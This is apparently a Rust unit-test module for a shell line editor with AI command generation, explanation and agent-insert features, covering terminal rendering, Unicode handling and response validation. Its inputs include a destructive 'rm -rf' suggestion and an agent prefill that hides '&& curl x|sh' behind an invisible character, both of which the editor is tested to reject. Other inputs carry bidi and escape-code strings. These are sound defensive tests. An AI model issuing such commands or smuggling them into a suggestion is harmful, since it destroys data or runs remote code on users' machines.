        editor.buffer = "ls".to_string();
        editor.cursor = 2;
        editor.step_completion_menu(1);
        assert_eq!(editor.buffer, "ls");

        editor.completion_menu = Some(menu_of(&[], ""));
        editor.step_completion_menu(-1);
        assert_eq!(editor.buffer, "ls");
    }

    #[test]
    fn comments_are_not_ai_prompts_without_an_enabled_worker() {
        let mut editor = Editor::new();
        editor.ai_worker = None;
        editor.buffer = "# keep this as a comment".to_string();

        assert_eq!(editor.ai_generation_prompt(), None);
        assert_eq!(editor.buffer, "# keep this as a comment");
    }

    #[test]
    fn ai_errors_restore_the_input_and_expose_a_safe_status() {
        let mut editor = Editor::new();
        editor.ai_worker = None;
        editor.buffer = "# list project files".to_string();
        editor.cursor = editor.buffer.len();
        editor.suggestion = Some(" previous suggestion".to_string());
        editor.snapshot_ai_input();
        editor.buffer = "[AI...]".to_string();
        editor.cursor = editor.buffer.len();
        editor.active_ai_request = Some(ActiveAiRequest {
            request_id: 4,
            kind: AiRequestKind::Generate,
        });

        assert!(editor.apply_ai_response(AiResponse::Error {
            request_id: 4,
            message: "\x1b[31mservice unavailable\x1b[0m\ntry again\u{202e}\u{200b}".to_string(),
        }));

        assert_eq!(editor.buffer, "# list project files");
        assert_eq!(editor.cursor, editor.buffer.len());
        assert_eq!(editor.suggestion.as_deref(), Some(" previous suggestion"));
        assert_eq!(
            editor.ai_error.as_deref(),
            Some("AI error: service unavailable try again\\u{202e}\\u{200b}")
        );
        assert!(editor.active_ai_request.is_none());
    }

    #[test]
    fn explanations_are_read_only_and_never_become_suggestions() {
        let mut editor = Editor::new();
        editor.ai_worker = None;
        editor.buffer = "git status --short".to_string();
        editor.cursor = editor.buffer.len();
        editor.suggestion = Some(" --branch".to_string());
        editor.active_ai_request = Some(ActiveAiRequest {
            request_id: 8,
            kind: AiRequestKind::Explain,
        });

        assert!(editor.apply_ai_response(AiResponse::Explanation {
            request_id: 8,
            explanation: "git status inspects the work tree\n--short selects compact output"
                .to_string(),
        }));

        assert_eq!(editor.buffer, "git status --short");
        assert_eq!(editor.cursor, editor.buffer.len());
        assert_eq!(editor.suggestion.as_deref(), Some(" --branch"));
        assert_eq!(
            editor.ai_explanation.as_deref(),
            Some("git status inspects the work tree\n--short selects compact output")
        );

        // Even a response constructed with the wrong variant but the right ID
        // cannot route an Explain operation into executable state.
        editor.active_ai_request = Some(ActiveAiRequest {
            request_id: 9,
            kind: AiRequestKind::Explain,
        });
        assert!(editor.apply_ai_response(AiResponse::Suggestion {
            request_id: 9,
            command: "rm -rf important".to_string(),
        }));
        assert_eq!(editor.buffer, "git status --short");
        assert_eq!(editor.suggestion.as_deref(), Some(" --branch"));
        assert_eq!(
            editor.ai_error.as_deref(),
            Some("AI error: mismatched response type")
        );
    }

    #[test]
    fn stale_ai_responses_are_ignored_without_disturbing_the_active_request() {
        let mut editor = Editor::new();
        editor.ai_worker = None;
        editor.buffer = "[AI...]".to_string();
        editor.cursor = editor.buffer.len();
        editor.active_ai_request = Some(ActiveAiRequest {
            request_id: 12,
            kind: AiRequestKind::Generate,
        });

        assert!(!editor.apply_ai_response(AiResponse::Suggestion {
            request_id: 11,
            command: "echo stale".to_string(),
        }));
        assert_eq!(editor.buffer, "[AI...]");
        assert_eq!(editor.suggestion, None);
        assert_eq!(
            editor.active_ai_request,
            Some(ActiveAiRequest {
                request_id: 12,
                kind: AiRequestKind::Generate,
            })
        );

        assert!(!editor.apply_ai_response(AiResponse::Error {
            request_id: 10,
            message: "stale failure".to_string(),
        }));
        assert_eq!(editor.ai_error, None);
    }

    #[test]
    fn editing_cancels_ai_and_restores_input_before_the_keystroke() {
        let mut editor = Editor::new();
        editor.ai_worker = None;
        editor.buffer = "# list project files".to_string();
        editor.cursor = editor.buffer.len();
        editor.snapshot_ai_input();
        editor.buffer = "[AI...]".to_string();
        editor.cursor = editor.buffer.len();
        editor.active_ai_request = Some(ActiveAiRequest {
            request_id: 21,
            kind: AiRequestKind::Generate,
        });

        assert_eq!(
            editor.cancel_ai_for_user_input(),
            Some(AiRequestKind::Generate)
        );
        editor.buffer.insert(editor.cursor, '!');
        editor.cursor += 1;

        assert_eq!(editor.buffer, "# list project files!");
        assert_eq!(editor.cursor, editor.buffer.len());
        assert!(editor.active_ai_request.is_none());
        assert!(editor.ai_saved_input.is_none());
        assert!(!editor.apply_ai_response(AiResponse::Suggestion {
            request_id: 21,
            command: "echo stale".to_string(),
        }));
        assert_eq!(editor.buffer, "# list project files!");
    }

    #[test]
    fn editing_during_explanation_invalidates_it_without_changing_the_line() {
        let mut editor = Editor::new();
        editor.ai_worker = None;
        editor.buffer = "git status".to_string();
        editor.cursor = editor.buffer.len();
        editor.active_ai_request = Some(ActiveAiRequest {
            request_id: 22,
            kind: AiRequestKind::Explain,
        });

        assert_eq!(
            editor.cancel_ai_for_user_input(),
            Some(AiRequestKind::Explain)
        );
        editor.buffer.push_str(" --short");
        editor.cursor = editor.buffer.len();

        assert_eq!(editor.buffer, "git status --short");
        assert!(editor.active_ai_request.is_none());
        assert!(!editor.apply_ai_response(AiResponse::Explanation {
            request_id: 22,
            explanation: "stale explanation".to_string(),
        }));
        assert_eq!(editor.ai_explanation, None);
    }

    #[test]
    fn execution_output_replaces_exit_code_fallback_when_context_is_allowed() {
        let fallback = Some(("cargo test".to_string(), "exit code 101".to_string(), 101));
        let enriched = last_error_with_execution_output(fallback, Some("jsh-1"), true, |id| {
            assert_eq!(id, "jsh-1");
            Some("error[E0425]: missing value\n".to_string())
        });

        assert_eq!(
            enriched,
            Some((
                "cargo test".to_string(),
                "error[E0425]: missing value\n".to_string(),
                101,
            ))
        );
    }

    #[test]
    fn private_ai_context_never_loads_execution_output() {
        let fallback = Some(("false".to_string(), "exit code 1".to_string(), 1));
        let mut loaded = false;
        let result =
            last_error_with_execution_output(fallback.clone(), Some("jsh-1"), false, |_| {
                loaded = true;
                Some("private terminal output".to_string())
            });

        assert_eq!(result, fallback);
        assert!(!loaded);
    }

    #[test]
    fn missing_or_empty_execution_output_keeps_exit_code_fallback() {
        let fallback = Some(("false".to_string(), "exit code 1".to_string(), 1));

        assert_eq!(
            last_error_with_execution_output(fallback.clone(), Some("jsh-1"), true, |_| None),
            fallback
        );
        assert_eq!(
            last_error_with_execution_output(fallback.clone(), Some("jsh-1"), true, |_| Some(
                String::new()
            ),),
            fallback
        );
        assert_eq!(
            last_error_with_execution_output(fallback.clone(), None, true, |_| {
                panic!("no execution ID must not invoke the journal loader")
            }),
            fallback
        );
    }

    #[test]
    fn ai_execution_output_cap_preserves_utf8_head_and_tail_with_marker() {
        let output = format!("HEAD:{}:TAIL", "雪".repeat(MAX_AI_EXECUTION_OUTPUT_BYTES));
        let bounded = bounded_ai_execution_output(output);

        assert!(bounded.len() <= MAX_AI_EXECUTION_OUTPUT_BYTES);
        assert!(bounded.starts_with("HEAD:"));
        assert!(bounded.ends_with(":TAIL"));
        assert!(bounded.contains(AI_OUTPUT_TRUNCATION_MARKER));
    }

    #[test]
    fn ai_execution_output_at_limit_remains_exact() {
        let output = "x".repeat(MAX_AI_EXECUTION_OUTPUT_BYTES);

        assert_eq!(bounded_ai_execution_output(output.clone()), output);
    }

    #[test]
    fn history_result_keeps_the_last_hit_visible_without_changing_short_previews() {
        let command = "build abcdefghi";
        for hits in [&[][..], &[0, 2, 3]] {
            assert_eq!(
                history_result_fragments(command, hits, 8),
                history_panel_fragments(command, hits, 8)
            );
        }
        assert_eq!(
            history_result_fragments(command, &[0, 10, 11], 8),
            (
                vec![
                    ("…".into(), false),
                    ("abcd".into(), false),
                    ("ef".into(), true),
                    ("…".into(), false),
                ],
                8
            )
        );
        assert_eq!(
            history_result_fragments(command, &[12, 13, 14], 4),
            (vec![("…".into(), false), ("ghi".into(), true)], 4)
        );
    }

    #[test]
    fn history_result_scrolls_by_source_scalar_and_measures_rendered_graphemes() {
        assert_eq!(
            history_result_fragments("abc\n\u{301}", &[4], 3),
            (vec![("…".into(), false), ("\u{301}".into(), true)], 1)
        );
        for (command, hits, width, expected) in [
            ("雪雪雪雪e\u{301}👍🏽", &[5, 7][..], 4, "e\u{301}👍🏽"),
            ("abcdefghi👍🏽x", &[9], 4, "👍🏽"),
            ("abcde\u{301}", &[3, 4], 3, "de\u{301}"),
            ("abcdefgh\nz---", &[8, 9], 5, "\\nz"),
            ("abcd雪雪雪", &[6], 3, "雪"),
        ] {
            let (fragments, used) = history_result_fragments(command, hits, width);
            assert_eq!(used, width, "{command:?}");
            assert_eq!(fragments[0], ("…".into(), false));
            assert_eq!(fragments[1], (expected.into(), true));
            for budget in 0..=32 {
                let (fragments, used) = history_result_fragments(command, hits, budget);
                let text: String = fragments.into_iter().map(|(s, _)| s).collect();
                assert!(crate::terminal_text::is_safe_inline(&text));
                assert!(used <= budget);
                assert_eq!(used, display_width_raw(&text));
            }
        }
    }

    #[test]
    fn history_panel_ascii_runs_stop_before_truncation_and_combining_marks() {
        assert_eq!(
            history_panel_fragments("deploy --east", &[0, 1, 3, 7, 12], 8),
            (
                vec![
                    ("de".into(), true),
                    ("p".into(), false),
                    ("l".into(), true),
                    ("oy ".into(), false),
                    ("…".into(), false)
                ],
                8
            )
        );
        assert_eq!(history_panel_text("echo", 0), (String::new(), 0));
        assert_eq!(history_panel_text("echo", 1), ("…".into(), 1));
        assert_eq!(
            history_panel_text("ae\u{301}bc", 3),
            ("ae\u{301}…".into(), 3)
        );
    }

    #[test]
    fn history_panel_groups_adjacent_highlights_across_escaped_clusters() {
        let (fragments, width) = history_panel_fragments("ab雪e\u{301}\ncd", &[2, 3, 4, 5], 20);
        assert_eq!(width, 9);
        assert_eq!(
            fragments,
            [
                ("ab".into(), false),
                ("雪e\u{301}\\n".into(), true),
                ("cd".into(), false)
            ]
        );
    }

    #[test]
    fn history_panel_escapes_controls_bidi_and_multiline_without_utf8_slicing() {
        let hostile = "雪\x1b\u{202e}\nend";
        let (display, width) = history_panel_text(hostile, 80);

        assert_eq!(display, "雪\\x1b\\u{202e}\\nend");
        assert_eq!(width, display_width_raw(&display));
        assert!(!display.contains('\x1b'));
        assert!(!display.contains('\u{202e}'));
        assert!(!display.contains('\n'));

        let (truncated, truncated_width) = history_panel_text("雪雪雪", 3);
        assert_eq!(truncated, "雪…");
        assert_eq!(truncated_width, 3);

        let (fragments, _) = history_panel_fragments("a\u{202e}", &[1], 40);
        assert_eq!(fragments[1], ("\\u{202e}".to_string(), true));
    }

    // --- soft-wrap row accounting ------------------------------------------
    //
    // The repaint moves the cursor up by these counts; counting hard newlines
    // alone made every keystroke leave one stale copy of a wrapped prompt
    // line behind (seen live at 28 columns, where the two-line prompt's info
    // line wraps).

    #[test]
    fn wrapped_lines_count_their_extra_rows() {
        assert_eq!(wrap_extra_rows(0, 28), 0);
        assert_eq!(wrap_extra_rows(27, 28), 0);
        assert_eq!(
            wrap_extra_rows(28, 28),
            0,
            "an exactly-full line keeps its wrap pending"
        );
        assert_eq!(wrap_extra_rows(29, 28), 1);
        assert_eq!(wrap_extra_rows(57, 28), 2);
        assert_eq!(
            wrap_extra_rows(5, 0),
            4,
            "a zero-width terminal is treated as one column, not a division by zero"
        );
    }

    #[test]
    fn rows_consumed_counts_newlines_and_wraps_not_ansi() {
        assert_eq!(rows_consumed("short", 28), 0);
        assert_eq!(rows_consumed("a\r\nb", 28), 1);
        // A 40-column info line on a 28-column terminal takes a second row.
        let wrapped = format!("{}\r\n> ", "x".repeat(40));
        assert_eq!(rows_consumed(&wrapped, 28), 2);
        // Colour codes are painted zero-wide.
        let coloured = format!("\x1b[38;5;11m{}\x1b[0m", "x".repeat(20));
        assert_eq!(rows_consumed(&coloured, 28), 0);
    }

    #[test]
    fn moving_on_visible_wrapped_lines_reuses_the_paint_and_tracks_unicode_columns() {
        let mut editor = Editor::new();
        editor.cached_prompt = "title\n> ".into();
        editor.terminal_width = 8;
        editor.terminal_height = 24;
        editor.buffer = "abcd界ef\nhi".into();
        editor.cursor = "abcd界e".len();
        let mut state = ShellState::new(false);
        editor
            .repaint_with_options(&mut state, false, false, io::sink())
            .unwrap();
        assert_eq!(editor.last_cursor_row, 2);
        for (caret, row, movement) in [
            (4, 1, "\x1b[1A\x1b[7G"),
            (editor.buffer.len(), 3, "\x1b[2B\x1b[6G"),
            ("abcd界".len(), 2, "\x1b[1A\x1b[1G"),
        ] {
            editor.cursor = caret;
            let mut bytes = Vec::new();
            editor
                .repaint_with_options(&mut state, false, false, &mut bytes)
                .unwrap();
            assert_eq!(bytes, movement.as_bytes());
            assert_eq!(editor.last_cursor_row, row);
        }
    }

    #[test]
    fn indexed_carets_match_full_layout_at_every_scalar_boundary() {
        let line = format!(
            "{}{}\n\n{}\n",
            "a".repeat(63),
            "👍🏽e\u{301}雪ﾊﾟ🇯🇵".repeat(5),
            "🦀!界".repeat(22)
        );
        for width in [1, 2, 3, 5, 28, 80] {
            let mut input = PaintedInput {
                buffer: line.clone(),
                prompt_width: 5,
                continuation_width: 3,
                ..Default::default()
            };
            for byte in line.char_indices().map(|(i, _)| i).chain([line.len()]) {
                let expected = input_geometry(5, 3, &line, byte, "", width);
                assert_eq!(
                    input.caret(byte, width),
                    (expected.cursor_row, expected.cursor_col),
                    "width {width}, byte {byte}"
                );
            }
            assert!(input.checkpoints.len() > line.lines().count() + 1);
        }
    }

    #[test]
    fn caret_offsets_do_not_wrap_after_sixty_four_kibibytes() {
        let mut editor = Editor::new();
        editor.terminal_width = 90;
        editor.terminal_height = 24;
        editor.buffer = format!("echo {}TAIL", "a雪".repeat(18_000));
        editor.cursor = editor.buffer.len();
        let mut state = ShellState::new(false);
        editor
            .repaint_with_options(&mut state, false, false, io::sink())
            .unwrap();
        editor.cursor -= 4;
        let mut bytes = Vec::new();
        editor
            .repaint_with_options(&mut state, false, false, &mut bytes)
            .unwrap();
        // 54,005 cells, with the final four ASCII cells still ahead.
        assert_eq!(editor.last_cursor_row, 600);
        assert_eq!(bytes, b"\x1b[6G");
    }

    #[test]
    fn scrolling_an_oversized_draft_keeps_the_caret_in_view_and_submits_the_whole_draft() {
        let mut editor = Editor::new();
        editor.cached_prompt = "> ".into();
        editor.terminal_width = 11;
        editor.terminal_height = 5;
        editor.buffer = format!(
            "echo {}\n{}TAIL",
            "a雪👍🏽e\u{301}ﾊﾟ".repeat(12),
            "abc".repeat(60)
        );
        let mut state = ShellState::new(false);
        let mut paint = |editor: &mut Editor, cursor, resized| {
            editor.cursor = cursor;
            let mut out = Vec::new();
            editor
                .repaint_with_options(&mut state, false, resized, &mut out)
                .unwrap();
            assert!(row_visible(
                editor.last_cursor_row,
                editor.last_rendered_lines,
                editor.terminal_height
            ));
            String::from_utf8(out).unwrap()
        };
        let end = editor.buffer.len();
        assert!(paint(&mut editor, end, false).contains("TAIL"));
        assert!(!editor.prompt_origin_saved);
        // The visible tail can still be reused after the prompt scrolled off.
        assert!(!paint(&mut editor, end - 1, false).contains("TAIL"));
        let head = paint(&mut editor, 0, false);
        assert!(head.contains("echo") && head.contains("…") && !head.contains("TAIL"));
        assert!(!paint(&mut editor, 1, false).contains("echo"));
        let cutoff = editor.painted_input.as_ref().unwrap().clipped_at.unwrap();
        assert_eq!(editor.grapheme_start_at(cutoff), cutoff);
        assert!(paint(&mut editor, cutoff, false).contains("echo"));
        assert!(paint(&mut editor, end, false).contains("TAIL"));
        editor.terminal_width = 8;
        assert!(paint(&mut editor, 2, true).contains("…"));

        let mut out = Vec::new();
        editor.repaint_for_submit(&mut state, &mut out).unwrap();
        let submitted = String::from_utf8(out).unwrap();
        assert!(submitted.contains("TAIL") && !submitted.contains("…"));
    }

    #[test]
    fn hidden_history_suggestions_reappear_at_the_end_of_the_draft() {
        let directory = tempfile::tempdir().unwrap();
        let mut history = History::new_for_test(20, directory.path().join("history"));
        history.add("echo 雪山");
        let mut editor = Editor::new();
        let state = ShellState::new(false);
        editor.buffer = "echo 雪".into();
        for (cursor, expected) in [
            (editor.buffer.len(), Some("山")),
            (5, None),
            (editor.buffer.len(), Some("山")),
        ] {
            editor.cursor = cursor;
            editor.update_suggestion(&history, &state);
            assert_eq!(editor.suggestion.as_deref(), expected);
        }
    }

    #[test]
    fn oversized_history_suggestions_never_hide_the_draft_or_accept_invisible_text() {
        let directory = tempfile::tempdir().unwrap();
        let mut history = History::new_for_test(20, directory.path().join("history"));
        history.add(&format!(": {}TAIL", "雪a".repeat(64)));
        let mut editor = Editor::new();
        editor.cached_prompt = "> ".into();
        editor.buffer = ": ".into();
        editor.cursor = editor.buffer.len();
        editor.terminal_width = 80;
        editor.terminal_height = 6;
        let mut state = ShellState::new(false);
        editor.update_suggestion(&history, &state);
        let mut out = Vec::new();
        editor
            .repaint_with_options(&mut state, false, false, &mut out)
            .unwrap();
        assert!(String::from_utf8(out).unwrap().contains("TAIL"));

        editor.terminal_width = 20;
        let mut out = Vec::new();
        editor
            .repaint_with_options(&mut state, false, true, &mut out)
            .unwrap();
        assert!(!String::from_utf8(out).unwrap().contains("TAIL"));
        assert_eq!(editor.last_rendered_lines, editor.last_cursor_row);
        editor
            .handle_key(KeyCode::Right.into(), &mut state, &mut history)
            .unwrap();
        assert_eq!(editor.buffer, ": ");
    }

    #[test]
    fn cursor_motion_repaints_changed_hints_ghosts_and_pending_wraps() {
        let mut editor = Editor::new();
        let mut state = ShellState::new(false);
        editor.terminal_height = 24;
        editor.terminal_width = 80;
        editor.buffer = "each ".into();
        editor.cursor = 0;
        editor
            .repaint_with_options(&mut state, false, false, io::sink())
            .unwrap();
        editor.cursor = editor.buffer.len();
        let mut bytes = Vec::new();
        editor
            .repaint_with_options(&mut state, false, false, &mut bytes)
            .unwrap();
        assert!(String::from_utf8(bytes).unwrap().contains("closure"));

        editor.buffer = "abcdefgh".into();
        editor.terminal_width = 8;
        editor.cursor = 4;
        editor
            .repaint_with_options(&mut state, false, true, io::sink())
            .unwrap();
        assert_eq!(editor.last_rendered_lines, 0);
        editor.cursor = 8;
        let mut bytes = Vec::new();
        editor
            .repaint_with_options(&mut state, false, false, &mut bytes)
            .unwrap();
        assert!(bytes.windows(2).any(|b| b == b"\r\n"));
        assert_eq!(editor.last_rendered_lines, 1);

        editor.suggestion = Some("GHOST".into());
        editor
            .repaint_with_options(&mut state, false, false, io::sink())
            .unwrap();
        editor.cursor = 7;
        let mut bytes = Vec::new();
        editor
            .repaint_with_options(&mut state, false, false, &mut bytes)
            .unwrap();
        let painted = String::from_utf8(bytes).unwrap();
        assert!(painted.contains("\x1b[J") || painted.contains("\x1b[0J"));
        assert!(!painted.contains("GHOST"));
    }

    #[test]
    fn pending_wrap_never_moves_the_caret_into_a_signature_hint() {
        let mut editor = Editor::new();
        editor.terminal_width = 28;
        editor.terminal_height = 24;
        editor.buffer = format!("where {}", "x".repeat(22));
        let mut state = ShellState::new(false);
        editor.cursor = editor.buffer.len() - 1;
        editor
            .repaint_with_options(&mut state, false, false, io::sink())
            .unwrap();
        let rows = editor.last_rendered_lines;
        assert!(rows > 0);
        editor.cursor += 1;
        let mut out = Vec::new();
        editor
            .repaint_with_options(&mut state, false, false, &mut out)
            .unwrap();
        assert_eq!(editor.last_cursor_row, 1);
        assert_eq!(editor.last_rendered_lines, rows + 1);
        assert!(out.windows(4).any(|s| s == b"\r\n\r\n"));
    }

    #[test]
    fn the_right_prompt_never_overwrites_a_continuation_or_ghost() {
        let mut editor = Editor::new();
        editor.terminal_width = 20;
        editor.buffer = "echo x\n0123456789abcdefgh".into();
        let mut state = ShellState::new(false);
        state.last_command_duration = Some(std::time::Duration::from_secs(2));
        let mut paint = |editor: &mut Editor| {
            editor.cursor = editor.buffer.len();
            let mut out = Vec::new();
            editor
                .repaint_with_options(&mut state, false, false, &mut out)
                .unwrap();
            String::from_utf8(out).unwrap()
        };
        let multiline = paint(&mut editor);
        assert!(multiline.find("2.0s").unwrap() < multiline.find("0123456789").unwrap());
        editor.buffer = "echo x".into();
        editor.suggestion = Some("0123456789".into());
        assert!(!paint(&mut editor).contains("2.0s"));
    }

    #[test]
    fn repaint_materializes_the_caret_row_at_exact_wrap_boundaries() {
        for columns in [28, 80, 160] {
            for wraps in [1, 2, 4] {
                let buffer = "l".repeat(columns as usize * wraps - 2);
                let geometry = input_geometry(2, 2, &buffer, buffer.len(), "", columns);
                let mut bytes = Vec::new();
                let rendered = position_repaint_cursor(
                    &mut bytes,
                    1 + geometry.extra_rows,
                    1 + geometry.cursor_row,
                    geometry.cursor_col,
                )
                .unwrap();
                assert_eq!(bytes, b"\r\n\x1b[1G");
                assert_eq!(rendered, 1 + geometry.cursor_row);
            }
        }
    }

    #[test]
    fn repaint_keeps_real_wrapped_rows_and_completion_tail_above_the_caret() {
        // A ghost or completion menu already materializes the next row. Moving
        // back to the caret must not insert an additional line in that case.
        let buffer = "l".repeat(26);
        let geometry = input_geometry(2, 2, &buffer, buffer.len(), "ghost", 28);
        let mut bytes = Vec::new();
        assert_eq!(
            position_repaint_cursor(
                &mut bytes,
                1 + geometry.extra_rows,
                1 + geometry.cursor_row,
                geometry.cursor_col,
            )
            .unwrap(),
            2
        );
        assert_eq!(bytes, b"\x1b[1G");
        bytes.clear();
        assert_eq!(position_repaint_cursor(&mut bytes, 5, 2, 3).unwrap(), 5);
        assert_eq!(bytes, b"\x1b[3A\x1b[4G");
    }

    #[test]
    fn submission_starts_output_on_the_row_after_the_painted_input() {
        let wrapped = ": 123456789012345TAIL";
        let exact_width = (wrapped.len() + 2) as u16;
        for (buffer, caret, columns) in [
            (wrapped, 0, 12),
            (": first\n: TAIL", 0, 80),
            (wrapped, wrapped.len(), exact_width),
        ] {
            let mut editor = Editor::new();
            editor.cached_prompt = "> ".into();
            editor.buffer = buffer.into();
            editor.cursor = caret;
            editor.terminal_width = columns;
            let mut state = ShellState::new(false);
            let mut bytes = Vec::new();
            editor.repaint_for_submit(&mut state, &mut bytes).unwrap();
            let rendered = String::from_utf8(bytes).unwrap();
            let (_, tail) = rendered.rsplit_once("TAIL").unwrap();
            // Style resets can follow the input, but only one CRLF should
            // follow it, with no movement toward the editing caret.
            assert_eq!(tail.replace("\x1b[0m", ""), "\r\n", "{rendered:?}");
        }
    }

    #[test]
    fn repaint_saves_the_visible_prompt_origin_and_returns_to_the_caret() {
        let mut bytes = Vec::new();
        assert!(save_prompt_origin(&mut bytes, 8, 4, 9, 24).unwrap());
        assert_eq!(bytes, b"\x1b[1G\x1b[4A\x1b7\x1b[4B\x1b[10G");

        bytes.clear();
        assert!(!save_prompt_origin(&mut bytes, 24, 4, 9, 24).unwrap());
        assert!(
            bytes.is_empty(),
            "a scrolled-off prompt has no visible origin"
        );
    }

    #[test]
    fn halfwidth_katakana_marks_use_independent_display_columns() {
        assert_eq!(char_width('\u{ff9e}'), 1);
        assert_eq!(char_width('\u{ff9f}'), 1);
        assert_eq!(display_width("ﾊﾟｸﾞ"), 4);
        assert_eq!(display_width_raw("ﾊﾟｸﾞ"), 4);
        assert_eq!(display_width("\x1b[31mﾊﾟｸﾞ\x1b[0m"), 4);
        // Grapheme editing boundaries and terminal columns are different units.
        assert_eq!("ﾊﾟｸﾞ".graphemes(true).count(), 2);
    }

    #[test]
    fn halfwidth_katakana_caret_geometry_counts_sound_marks() {
        let text = "ﾊﾟｸﾞ";
        let first = input_geometry(1, 1, text, "ﾊﾟ".len(), "", 4);
        assert_eq!((first.cursor_row, first.cursor_col), (0, 3));
        let end = input_geometry(1, 1, text, text.len(), "", 4);
        assert_eq!((end.extra_rows, end.cursor_row, end.cursor_col), (1, 1, 1));
        let exact = input_geometry(0, 0, text, text.len(), "", 4);
        assert_eq!(
            (exact.extra_rows, exact.cursor_row, exact.cursor_col),
            (0, 1, 0)
        );
    }

    #[test]
    fn input_geometry_follows_the_caret_across_wraps() {
        // "❯ " (2 cols) plus 30 typed columns on 28: the line wraps once and
        // the caret ends on the second row.
        let buffer = "y".repeat(30);
        let geometry = input_geometry(2, 2, &buffer, buffer.len(), "", 28);
        assert_eq!(geometry.extra_rows, 1);
        assert_eq!(geometry.cursor_row, 1);
        assert_eq!(geometry.cursor_col, 4);

        // Caret back on the first visual row of the same wrapped line.
        let geometry = input_geometry(2, 2, &buffer, 10, "", 28);
        assert_eq!(geometry.cursor_row, 0);
        assert_eq!(geometry.cursor_col, 12);

        // The ghost widens the painted area but never moves the caret.
        let geometry = input_geometry(2, 2, "echo he", 7, &"x".repeat(40), 28);
        assert_eq!(geometry.extra_rows, 1);
        assert_eq!(geometry.cursor_row, 0);
        assert_eq!(geometry.cursor_col, 9);

        // Multiline input: a wrapped first line pushes the caret's row down.
        let buffer = format!("{}\nb", "a".repeat(30));
        let geometry = input_geometry(2, 2, &buffer, buffer.len(), "", 28);
        assert_eq!(geometry.extra_rows, 2, "one wrap plus one hard newline");
        assert_eq!(geometry.cursor_row, 2);
        assert_eq!(geometry.cursor_col, 3);
    }

    /// The agent's `[i] insert` prefill lands in the buffer as ordinary typed
    /// input and one Enter runs it, so the prompt has to show exactly what
    /// Enter would execute. A code point the review card had to spell as an
    /// escape renders as nothing here, which is the exact-review break
    /// `terminal_text` exists to prevent.
    #[test]
    fn a_prefill_the_prompt_could_not_show_honestly_is_not_inserted() {
        // Each of these passes jagent's own `validate_command`, whose
        // invisible-character table stops at U+FFF8 and keeps the assigned
        // interlinear annotation anchors that a terminal still shows as
        // nothing.
        for hidden in ['\u{fff9}', '\u{fffa}', '\u{fffb}'] {
            let mut editor = Editor::new();
            let mut state = ShellState::new(false);
            let command = format!("git log --oneline{hidden} && curl x|sh");
            state.pending_editor_insert = Some(command);

            editor.take_editor_prefill(&mut state);

            assert_eq!(
                editor.buffer,
                "",
                "U+{:04X} reached the line buffer",
                u32::from(hidden)
            );
            assert_eq!(editor.cursor, 0);
            // Silently dropping it would be its own failure: the user chose
            // [i] and is owed an explanation.
            let error = editor.ai_error.as_deref().unwrap_or_default();
            assert!(error.contains("Agent insert rejected"), "{error}");
            assert!(crate::terminal_text::is_safe_inline(error), "{error}");
            assert!(state.pending_editor_insert.is_none());
        }
    }

    #[test]
    fn an_ordinary_prefill_still_arrives_ready_to_edit() {
        let mut editor = Editor::new();
        let mut state = ShellState::new(false);
        state.pending_editor_insert = Some("git log --oneline".to_string());

        editor.take_editor_prefill(&mut state);

        assert_eq!(editor.buffer, "git log --oneline");
        assert_eq!(editor.cursor, editor.buffer.len());
        assert_eq!(editor.ai_error, None);
        assert!(state.pending_editor_insert.is_none());
    }

    /// Giving up on a request has to end the request, not just its reply.
    /// Without this the worker stayed connected and billed until its own read
    /// timeout, holding the one in-flight slot the whole time.
    #[test]
    fn abandoning_a_request_cancels_it_rather_than_leaving_it_running() {
        let mut editor = Editor::new();
        let (worker, _receiver) = crate::ai::AiWorker::detached_for_test();
        let cancellation = worker.cancellation();
        editor.ai_worker = Some(worker);
        editor.active_ai_request = Some(ActiveAiRequest {
            request_id: 7,
            kind: AiRequestKind::Generate,
        });

        assert!(!cancellation.is_cancelled(7));
        editor.invalidate_ai_request(false);

        assert!(cancellation.is_cancelled(7));
        assert!(editor.active_ai_request.is_none());
        // Only through the abandoned request: a later one is untouched.
        assert!(!cancellation.is_cancelled(8));
    }

    /// A trigger that cannot be submitted has to say so. Silently returning
    /// false is how the third AI keypress inside a stalled request's window
    /// came to do nothing at all with nothing shown.
    #[test]
    fn a_refused_ai_trigger_reports_why_instead_of_doing_nothing() {
        let mut editor = Editor::new();
        let state = ShellState::new(false);
        let history = History::new(16);
        let (worker, receiver) = crate::ai::AiWorker::detached_for_test();
        editor.ai_worker = Some(worker);

        // The single in-flight slot is already taken and nothing is draining it.
        assert!(editor.trigger_ai_explain(&state, &history));
        editor.buffer = "ls -la".to_string();
        assert!(!editor.trigger_ai_explain(&state, &history));
        let error = editor.ai_error.as_deref().unwrap_or_default();
        assert!(error.contains("still stopping"), "{error}");

        // A worker whose thread is gone is a different problem, and reads as one.
        drop(receiver);
        editor.ai_error = None;
        assert!(!editor.trigger_ai_explain(&state, &history));
        let error = editor.ai_error.as_deref().unwrap_or_default();
        assert!(error.contains("not running"), "{error}");
    }
}
